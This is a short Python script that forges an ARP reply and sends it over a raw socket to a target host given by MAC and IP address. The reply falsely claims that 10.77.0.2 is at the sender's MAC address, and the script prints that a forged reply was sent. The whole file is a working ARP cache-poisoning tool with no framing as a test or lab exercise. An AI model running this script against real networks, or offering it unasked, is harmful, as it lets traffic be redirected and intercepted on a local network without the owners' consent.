#!/usr/bin/env python3
import socket
import struct
import sys

iface, target_mac, target_ip = sys.argv[1:4]
mac = bytes.fromhex(target_mac.replace(":", ""))
target = socket.inet_aton(target_ip)
sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0806))
sock.bind((iface, 0))
source_mac = bytes.fromhex(open(f"/sys/class/net/{iface}/address", encoding="ascii").read().strip().replace(":", ""))
source_ip = socket.inet_aton("10.77.0.2")
ethernet = mac + source_mac + struct.pack("!H", 0x0806)
arp = struct.pack("!HHBBH6s4s6s4s", 1, 0x0800, 6, 4, 2, source_mac, source_ip, mac, target)
sock.send(ethernet + arp)
print("forged ordinary ARP reply sent")
